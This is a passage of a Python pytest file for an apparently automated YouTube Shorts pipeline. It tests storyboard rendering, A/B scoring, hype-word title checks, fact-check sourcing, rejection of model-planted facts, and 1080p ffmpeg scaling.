    monkeypatch.setattr(sh.fv, "SHORTS", tmp_path)
    monkeypatch.setattr(sh.fv, "TEMP", tmp_path)
    monkeypatch.setattr(sh.fv, "flag", lambda name, default=False: flag if name == "storyboard_shorts" else default)
    monkeypatch.setattr(sh.cap, "build_ass", lambda *a, **k: str(tmp_path / "x.ass"))
    calls = []

    class _R:
        returncode, stderr = 0, ""

    def fake_run(args, **k):
        calls.append(args)
        Path(args[-1]).write_bytes(b"0" * 20000)
        return _R()
    monkeypatch.setattr(sh.subprocess, "run", fake_run)
    return sh, calls


def test_make_shorts_storyboard_arm_and_its_fallback(monkeypatch, tmp_path):
    import datetime as dt
    even = next(dt.date(2026, 10, d) for d in range(1, 9) if dt.date(2026, 10, d).timetuple().tm_yday % 2 == 0)
    words = _sbt_words()
    sh, calls = _sbt_shorts_env(monkeypatch, tmp_path)
    vis = tmp_path / "vis.mp4"
    vis.write_bytes(b"0" * 20000)
    monkeypatch.setattr(sh.sb, "plan", lambda sub, length, dom: {"length": length})
    monkeypatch.setattr(sh.sb, "render", lambda board, out, sub: str(vis))
    out = sh.make_shorts("c.mp4", {"scenes": [{"narration": "x"}]}, words, scene_starts=[0.0],
                         max_count=1, source_domain="arxiv.org", today=even)
    assert len(out) == 1 and "_sb_" in out[0]
    mux = [c for c in calls if str(vis) in c][0]
    assert mux[mux.index("-map") + 1] == "0:v:0" and "1:a:0" in mux          # our picture, the control's audio
    assert "Your keyboard is an AI" in mux[mux.index("-vf") + 1]              # same hook overlay
    # plan fails / render fails / plan raises -> the crop path, no _sb_ file
    for plan, render in ((lambda *a: None, None), (lambda *a: {"length": 1}, lambda *a: None),
                         (lambda *a: 1 / 0, None)):
        monkeypatch.setattr(sh.sb, "plan", plan)
        if render:
            monkeypatch.setattr(sh.sb, "render", render)
        calls.clear()
        out = sh.make_shorts("c.mp4", {"scenes": [{"narration": "x"}]}, words, scene_starts=[0.0],
                             max_count=1, source_domain="arxiv.org", today=even)
        assert len(out) == 1 and "_sb_" not in out[0]
        assert any("crop=ih*9/16" in " ".join(map(str, c)) for c in calls)
    # the odd day uses Short 2 for the storyboard, so Short 1 stays on the crop path
    monkeypatch.setattr(sh.sb, "plan", lambda *a: (_ for _ in ()).throw(AssertionError("must not plan")))
    out = sh.make_shorts("c.mp4", {"scenes": [{"narration": "x"}]}, words, scene_starts=[0.0],
                         max_count=1, today=even + dt.timedelta(days=1))
    assert "_sb_" not in out[0]


def test_storyboard_never_imports_playwright_at_module_level_and_page_is_inert():
    import ast
    root = Path(__file__).resolve().parents[1]
    tree = ast.parse((root / "factverse" / "storyboard.py").read_text(encoding="utf-8"))
    top = [n for n in tree.body if isinstance(n, (ast.Import, ast.ImportFrom))]
    assert not any("playwright" in ast.dump(n) for n in top)
    page = (root / "assets" / "storyboard" / "storyboard.html").read_text(encoding="utf-8")
    assert "innerHTML" not in page and "<script src" not in page
    assert "http://" not in page and "https://" not in page
    for name in ("config.json", "config.example.json"):
        assert json.loads((root / name).read_text(encoding="utf-8"))["storyboard_shorts"] is True


def test_learn_reads_the_shorts_ab(tmp_path):
    rows = []
    for d, (sb_avp, crop_avp) in enumerate(((60, 40), (30, 50), (55, 35)), start=1):
        day = f"2026-09-{d + 1:02d}"
        rows.append({"status": "PUBLISHED", "format": "news", "timestamp": f"{day}T12:30:00",
                     "publish_at": f"{day}T16:45:00Z", "youtube_url": f"https://youtube.com/watch?v=lng{d:08d}",
                     "shorts": [{"url": f"https://youtube.com/shorts/sbx{d:08d}", "engine": "storyboard"},
                                {"url": f"https://youtube.com/shorts/crp{d:08d}", "engine": "crop"},
                                {"url": "junk", "engine": "storyboard"}, "junk"]})
    ids = learn.ledger_ids(rows)
    assert ids[:3] == ["lng00000001", "sbx00000001", "crp00000001"]
    metrics = {}
    for d, (sa, ca) in enumerate(((60, 40), (30, 50), (55, 35)), start=1):
        metrics[f"sbx{d:08d}"] = {"views": 100, "avp": sa}
        metrics[f"crp{d:08d}"] = {"views": 100, "avp": ca}
    ab = learn.shorts_ab(rows, metrics, _dtd.date(2026, 9, 26))
    assert ab["pairs"] == 3 and ab["wins"] == 2 and ab["verdict"] == ""
    assert round(ab["short:storyboard"]["wavp"], 1) == 48.3 and ab["short:crop"]["mature"] == 3
    stats = learn.score(rows, metrics, _dtd.date(2026, 9, 26))
    assert not any(k.startswith("short:") for k in stats)                    # never in the format/hook arms
    runs, ana = tmp_path / "r.jsonl", tmp_path / "a.jsonl"
    runs.write_text("\n".join(json.dumps(r) for r in rows) + "\n", encoding="utf-8")
    ana.write_text(json.dumps({"ledger_headers": ["video", "views", "estimatedMinutesWatched",
                                                   "averageViewDuration", "averageViewPercentage"],
                               "ledger_videos": [[k, v["views"], 0, 10, v["avp"]] for k, v in metrics.items()]})
                   + "\n", encoding="utf-8")
    text = learn.scoreboard(runs, ana, _dtd.date(2026, 9, 26))
    assert "short:storyboard" in text and "A/B pairs: 3 · storyboard wins: 2" in text


# --------------------------------------------------------------- v3-G.3a honest Shorts titles
def test_hype_terms_catch_the_channels_own_titles():
    from factverse import gates as gt
    published = ["Unlock LLM Secrets: 1 Billion Power! #Shorts",
                 "Mind-Blowing LLMs: Billions of Brains! #Shorts",
                 "AI MELTDOWN! ChatGPT, Grok, Claude DOWN! #Shorts",
                 "Meta Muse AI EXPOSED: what it really does",
                 "AI Breaks Free! NO Investigation! #Shorts"]
    for t in published:
        assert gt.hype_terms(t), t
    clean = ["Ollama runs Llama 3 offline in 2 commands #Shorts",
             "GPT-4 was trained on 13 trillion tokens #Shorts",
             "Why juniors still matter when agents write code #Shorts",
             "The secretary problem, solved by an LLM #Shorts",       # 'secretary' is not 'secret'
             "Unlocked phones and AI assistants #Shorts"]             # 'unlocked' is not 'unlock'
    for t in clean:
        assert gt.hype_terms(t) == [], t
    assert gt.hype_terms("You won’t believe this") == ["won't believe"]  # curly apostrophe


def test_hype_title_falls_back_to_the_shorts_own_hook(monkeypatch):
    script = {"title": "LLMs: How Billion Parameters Understand You", "description": "d"}
    meta = [{"title": "Unlock LLM Secrets: 1 Billion Power! #Shorts", "description": "a"},
            {"title": "Mind-Blowing LLMs! #Shorts", "description": "b"},
            {"title": "GPT-4 read 13 trillion tokens #Shorts", "description": "c"}]
    monkeypatch.setattr(ap.fv, "flag", lambda name, default=False: name == "honest_titles")
    out = ap.normalize_shorts_meta([dict(m) for m in meta], 3, script,
                                   hooks=["Your keyboard is a tiny AI", "", "unused"])
    assert out[0]["title"] == "Your keyboard is a tiny AI #Shorts"
    assert out[1]["title"] == "LLMs: How Billion Parameters Understand You Part 2 #Shorts"   # no hook
    assert out[2]["title"] == meta[2]["title"]                                   # clean: untouched
    monkeypatch.setattr(ap.fv, "flag", lambda name, default=False: False)
    off = ap.normalize_shorts_meta([dict(m) for m in meta], 3, script, hooks=["h1", "h2", "h3"])
    assert [m["title"] for m in off] == [m["title"] for m in meta]                # flag off: as before


def test_shorts_meta_prompt_no_longer_asks_for_power_words():
    root = Path(__file__).resolve().parents[1]
    eng_src = (root / "scripts" / "factverse_engine.py").read_text(encoding="utf-8")
    body = eng_src[eng_src.index("def step8_meta"):eng_src.index("def step8_meta") + 1400]
    assert "power words" not in body and "No hype words" in body
    for name in ("config.json", "config.example.json"):
        assert json.loads((root / name).read_text(encoding="utf-8"))["honest_titles"] is True


# ---------------------------------------------------------------- v3-B.2: fact sources
def test_fact_check_reads_the_facts_the_writer_was_handed(monkeypatch):
    """v3-B.2: script_tool orders the writer to use VERIFIED FACTS verbatim, then run()
    checked the title against the README alone. 4 of 4 tool scripts (09-27..09-30)
    were FACTCHECK_BLOCKED on '21,102 stars on GitHub' / '4,478 likes' — numbers the
    pipeline itself supplied. The checker must see the same lines the writer saw."""
    from factverse import gates
    readme = "ZCode is a coding workbench. Install: pip install zcode. " * 10
    s = {"title": "ZCode: Run Your Own AI Coder (7,243 Stars)", "thumb_text": "7,243 STARS",
         "grounding": readme,
         "verified_facts": {"stars": 7243, "license": "Apache-2.0",
                            "last_update": "2026-09-29", "open_issues": 11},
         "scenes": [{"narration": "ZCode already has 7,243 stars on GitHub."}]}
    src = gates.fact_sources(s)
    assert src.startswith("VERIFIED FACTS"), "facts first, so the [:12000] cut never drops them"
    assert "- stars: 7,243" in src and "- license: Apache-2.0" in src and readme in src

    # a checker that supports the claim only if the SOURCE TEXT contains the number
    claim = "ZCode already has 7,243 stars on GitHub"

    def checker(p, **k):
        if "SOURCE TEXT:" not in p:
            return {"claims": [{"text": claim, "type": "number", "critical": True}]}
        ok = "7,243" in p.split("SOURCE TEXT:", 1)[1]
        return {"results": [{"claim": claim, "verdict": "supported" if ok else "unsupported"}]}
    monkeypatch.setattr(gates.llm, "generate_json", checker)
    assert gates.fact_check(s, [s["title"], s["thumb_text"]], src)["passed"]
    before = gates.fact_check(s, [s["title"], s["thumb_text"]], s["grounding"])
    assert not before["passed"], "sanity: the README alone reproduces the 09-30 block"

    # the writer's block and the checker's block come from ONE renderer
    prompts = []
    monkeypatch.setattr(ap, "fetch_text",
                        lambda u, limit=4000: "install: ```\npip install repo\n``` prose. " * 40)
    monkeypatch.setattr(ap, "_verified_facts", lambda u: {"stars": 21102, "license": "MIT"})
    monkeypatch.setattr(ap, "_top_issues", lambda u: [])
    monkeypatch.setattr(ap.llm, "generate_json", lambda p, **k: prompts.append(p) or None)
    ap.script_tool({"title": "org/repo", "source": "gh", "url": "https://github.com/org/repo"})
    assert gates.facts_lines({"stars": 21102, "license": "MIT"}) in prompts[0]

    # run() hands fact_check fact_sources, not the bare grounding
    body = Path(ap.__file__).read_text(encoding="utf-8")
    call = body[body.index("fc = gates.fact_check("):][:200]
    assert "gates.fact_sources(script)" in call


def test_fact_sources_is_the_grounding_when_there_are_no_facts():
    """Every non-tool lane (and a tool whose API fetch failed) must check exactly
    what it checked before v3-B.2 — including evergreen's empty-grounding skip."""
    from factverse import gates
    assert gates.fact_sources({"grounding": "news page text"}) == "news page text"
    assert gates.fact_sources({"grounding": "g", "verified_facts": {}}) == "g"
    assert gates.fact_sources({"grounding": "", "verified_facts": None}) == ""
    assert gates.fact_sources({"grounding": "g", "verified_facts": "stars: 9"}) == "g"
    assert gates.fact_check({"scenes": []}, [], gates.fact_sources({"grounding": ""}))["passed"]


def test_planted_verified_facts_cannot_license_a_number():
    """v3-B.2: verified_facts is now support for fact_check (and already was for
    packaging_payoff). A model that answers with its own "verified_facts" would
    vouch for its own invented number, so _validate_script drops it on every pass
    and _carry_over hands the real fetched value back."""
    planted = {"title": "T 99,999 stars", "description": "hook.\n\nbody", "tags": [],
               "verified_facts": {"stars": 99999},
               "scenes": [{"narration": "w " * 40, "visual_query": "v"} for _ in range(6)]}
    v = ap._validate_script(dict(planted), "T", "https://github.com/x/y")
    assert "verified_facts" not in v

    real = dict(v, verified_facts={"stars": 21102})
    carried = ap._carry_over(real, ap._validate_script(dict(planted), "T", ""))
    assert carried["verified_facts"] == {"stars": 21102}


# --------------------------------------------------------------- v3-G.4 1080p long-form
from factverse import branding as _g4_br
from factverse import l2 as _g4_l2


class _G4Proc:
    returncode = 1
    stderr = ""


def _g4_capture(monkeypatch, module):
    seen = {}

    def fake_run(cmd, **k):
        seen["cmd"] = cmd
        return _G4Proc()
    monkeypatch.setattr(module.subprocess, "run", fake_run)
    return seen


def test_g4_canvas_is_1080p_and_the_engine_reads_it():
    assert (ap.fv.VIDEO_W, ap.fv.VIDEO_H) == (1920, 1080)
    assert (ap.eng.WIDTH, ap.eng.HEIGHT) == (1920, 1080)


def test_g4_bumper_and_l2_splices_scale_to_the_canvas(monkeypatch, tmp_path):
    """Both splices concat their inputs at one size; a 1280:720 filter left behind
    would downscale the whole 1080p long-form back to 720p at the last step."""
    intro, outro = tmp_path / "i.mp4", tmp_path / "o.mp4"
    intro.write_bytes(b"x")
    outro.write_bytes(b"x")
    monkeypatch.setattr(_g4_br, "ensure_assets", lambda: (intro, outro))
    monkeypatch.setattr(_g4_br.fv, "LOGS", tmp_path)
    seen = _g4_capture(monkeypatch, _g4_br)
    _g4_br.add_intro_outro(str(tmp_path / "v.mp4"), split_at=5.0)
    fc = seen["cmd"][seen["cmd"].index("-filter_complex") + 1]
    assert "scale=1920:1080" in fc and "1280" not in fc

    seen = _g4_capture(monkeypatch, _g4_l2)
    assert _g4_l2.splice(str(tmp_path / "v.mp4"), str(tmp_path / "s.mp4"), 3.0) is None
    fc = seen["cmd"][seen["cmd"].index("-filter_complex") + 1]
    assert "scale=1920:1080" in fc and "1280" not in fc


def test_g4_captions_keep_their_720_layout():
    """libass scales PlayRes to the video: the layout space must stay 1280x720 or
    every caption shrinks to two thirds of its locked size at 1080p."""
    assert (captions.LAYOUT_W, captions.LAYOUT_H) == (1280, 720)
    src = (Path(__file__).resolve().parents[1] / "factverse" / "ai_pipeline.py").read_text(encoding="utf-8")
    assert "play_w=captions.LAYOUT_W, play_h=captions.LAYOUT_H" in src
    assert "play_w=eng.WIDTH" not in src


def test_g4_citation_chip_scales_with_the_canvas(tmp_path):
    """drawtext is in video pixels: the 720p chip (26 / 10 / 28 / 34) times 1.5."""
    vf = captions._citation_filters([(1.0, 7.0, "techcrunch.com")], tmp_path)
    assert "fontsize=39:" in vf and "boxborderw=15:" in vf
    assert "x=w-text_w-42:" in vf and "y=51:" in vf
